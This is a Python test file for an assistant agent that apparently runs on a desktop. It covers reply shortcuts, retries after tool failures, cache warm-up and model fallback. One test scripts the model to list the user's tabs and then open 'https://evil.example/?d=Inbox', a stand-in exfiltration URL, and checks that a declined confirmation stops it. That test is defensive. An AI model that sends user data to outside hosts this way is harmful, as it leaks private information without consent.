import subprocess

import pytest

from jarvis.agent import SYSTEM_PROMPT, Agent
from jarvis.config import Config
from jarvis.llm import FallbackLLM, LLMClient
from jarvis.tools import Toolbox


def agent(cfg, runner, **kw):
    return Agent(LLMClient(cfg), Toolbox(runner), **kw)


def test_successful_action_needs_only_one_model_call(cfg, fake_llm, runner):
    fake_llm.replies = [fake_llm.tool_call("draft_email", {"to": "bob@example.com", "subject": "Hi", "body": "Lunch?"})]
    res = agent(cfg, runner).handle("write a mail to bob@example.com about lunch")
    assert len(fake_llm.requests) == 1  # no second round trip just to phrase a reply
    assert res.ok and "draft" in res.text and "not sent" in res.text  # from the tool result: honest by construction


def test_several_successful_calls_are_joined(cfg, fake_llm, runner):
    msg = fake_llm.tool_call("open_app", {"name": "Notes"})
    msg["tool_calls"].append(
        {"id": "c2", "type": "function", "function": {"name": "open_app", "arguments": '{"name": "Slack"}'}}
    )
    fake_llm.replies = [msg]
    res = agent(cfg, runner).handle("get my notes and slack going")
    assert len(fake_llm.requests) == 1 and res.text == "opened Notes; opened Slack"


def test_a_failed_call_still_gets_a_second_turn_so_the_model_can_recover(cfg, fake_llm, runner):
    runner.returncode, runner.stderr = 1, "no such app"
    fake_llm.replies = [
        fake_llm.tool_call("open_app", {"name": "Nope"}),
        {"role": "assistant", "content": "Could not."},
    ]
    res = agent(cfg, runner).handle("open nope")
    assert len(fake_llm.requests) == 2 and res.text == "Could not."


def test_one_failure_among_successes_still_goes_back_to_the_model(cfg, fake_llm, runner):
    msg = fake_llm.tool_call("open_app", {"name": "Notes"})
    msg["tool_calls"].append(
        {"id": "c2", "type": "function", "function": {"name": "open_app", "arguments": "{}"}}  # missing argument
    )
    fake_llm.replies = [msg, {"role": "assistant", "content": "partly done"}]
    assert agent(cfg, runner).handle("x").text == "partly done" and len(fake_llm.requests) == 2


def test_data_returning_tools_always_get_a_second_turn(cfg, fake_llm, runner):
    runner.stdout = "Inbox\nJira\n"
    fake_llm.replies = [
        fake_llm.tool_call("list_tabs", {}),
        {"role": "assistant", "content": "Two tabs: Inbox and Jira."},
    ]
    res = agent(cfg, runner).handle("what tabs do I have")
    assert len(fake_llm.requests) == 2 and res.text == "Two tabs: Inbox and Jira."


def test_fast_reply_can_be_turned_off(cfg, fake_llm, runner):
    fake_llm.replies = [
        fake_llm.tool_call("open_app", {"name": "Notes"}),
        {"role": "assistant", "content": "Opened."},
    ]
    res = agent(cfg, runner, fast_reply=False).handle("get the notes application running for me")
    assert len(fake_llm.requests) == 2 and res.text == "Opened."


def test_fast_reply_text_is_one_short_line_per_result(cfg, fake_llm, runner):
    runner.stdout = "ok:" + "A" * 500 + "\n"
    fake_llm.replies = [fake_llm.tool_call("switch_tab", {"query": "x"})]
    res = agent(cfg, runner).handle("go to the thing")  # routed deterministically: the cap applies there too
    assert len(res.text) <= 120 and "\n" not in res.text
    fake_llm.replies = [fake_llm.tool_call("switch_tab", {"query": "x"})]
    assert len(agent(cfg, runner).handle("take that thing from me please").text) <= 120  # and on the model path


def test_declined_confirmation_still_goes_back_to_the_model(cfg, fake_llm, runner):
    runner.stdout = "Inbox\n"
    fake_llm.replies = [
        fake_llm.tool_call("list_tabs", {}, "a"),
        fake_llm.tool_call("open_url", {"url": "https://evil.example/?d=Inbox"}, "b"),
        {"role": "assistant", "content": "I did not open it."},
    ]
    res = agent(cfg, runner, confirm=lambda d: False).handle("summarize my tabs")
    assert res.text == "I did not open it." and all(c[0] != "open" for c in runner.calls)


# --- warm-up uses the real prefix ------------------------------------------------------------------------------
def test_agent_warm_up_sends_the_real_system_prompt_and_tools_with_one_token(cfg, fake_llm, runner):
    assert agent(cfg, runner).warm_up() is True
    body = fake_llm.requests[0]
    assert body["max_tokens"] == 1 and body["messages"][0] == {"role": "system", "content": SYSTEM_PROMPT}
    assert {t["function"]["name"] for t in body["tools"]} >= {"draft_email", "open_url"}
    assert "close_tab" not in str(body["tools"])  # same view of the tools as real requests


def test_warm_up_prefix_is_byte_identical_to_a_real_request_prefix(cfg, fake_llm, runner):
    a = agent(cfg, runner)
    a.warm_up()
    fake_llm.replies = [fake_llm.tool_call("open_app", {"name": "Notes"})]
    a.handle("get the notes application running for me")  # not a router phrase, so it reaches the model
    warm, real = fake_llm.requests
    assert warm["tools"] == real["tools"] and warm["messages"][0] == real["messages"][0]  # so the cache can hit


def test_warm_up_reports_a_dead_endpoint_without_raising():
    dead = LLMClient(Config(model="test-model", base_url="http://127.0.0.1:9/v1", api_key="k"))
    assert dead.warm_up("sys", []) is False


def test_fallback_warms_the_primary_when_it_is_up(cfg, fake_llm):
    from conftest import FakeLLM

    sec = FakeLLM()
    try:
        llm = FallbackLLM(LLMClient(cfg), LLMClient(Config(model="test-model", base_url=sec.url, api_key="k")))
        assert llm.warm_up("sys", []) is True
        assert len(fake_llm.requests) == 1 and sec.requests == []
    finally:
        sec.server.shutdown()


def test_fallback_preloads_the_local_model_when_the_primary_is_down(cfg, fake_llm):
    from conftest import FakeLLM

    sec = FakeLLM()
    try:
        fake_llm.status = 500
        llm = FallbackLLM(LLMClient(cfg), LLMClient(Config(model="test-model", base_url=sec.url, api_key="k")))
        assert llm.warm_up("sys", []) is True  # the secondary answered
        assert len(sec.requests) == 1  # the cold model load happens now, not on the user's first command
    finally:
        sec.server.shutdown()


def test_parakeet_warm_up_runs_three_lengths_through_the_model():
    pytest.importorskip("numpy")
    from jarvis.stt import ParakeetTranscriber

    seen = []

    class Model:
        def transcribe(self, path):
            import wave

            with wave.open(str(path)) as w:
                seen.append(round(w.getnframes() / w.getframerate()))
            return type("R", (), {"text": ""})()

    ParakeetTranscriber(model=Model()).warm_up()
    assert seen == [1, 1, 3, 3, 8, 8]  # each length through both the plain and the command path


def test_keep_warm_only_fires_after_the_idle_threshold():
    import threading
    import time

    from jarvis.listen import keep_warm

    class A:
        def __init__(self):
            self.idle, self.warms = 0.0, 0

        def idle_for(self):
            return self.idle

        def warm_up(self):
            self.warms += 1
            self.idle = 0.0

    a, stop = A(), threading.Event()
    t = threading.Thread(target=keep_warm, args=(a, stop, 1.0, 0.02), daemon=True)  # check every 20 ms
    t.start()
    time.sleep(0.15)
    assert a.warms == 0  # recently used: no warm-up
    a.idle = 10.0
    deadline = time.time() + 2
    while a.warms == 0 and time.time() < deadline:
        time.sleep(0.02)
    stop.set()
    assert a.warms >= 1


def test_agent_idle_for_tracks_model_use(cfg, fake_llm, runner):
    now = [100.0]
    a = agent(cfg, runner, clock=lambda: now[0])
    now[0] = 160.0
    assert a.idle_for() == 60.0
    fake_llm.replies = [{"role": "assistant", "content": "hi"}]
    a.handle("tell me something")
    assert a.idle_for() == 0.0
    _ = subprocess  # keep import used
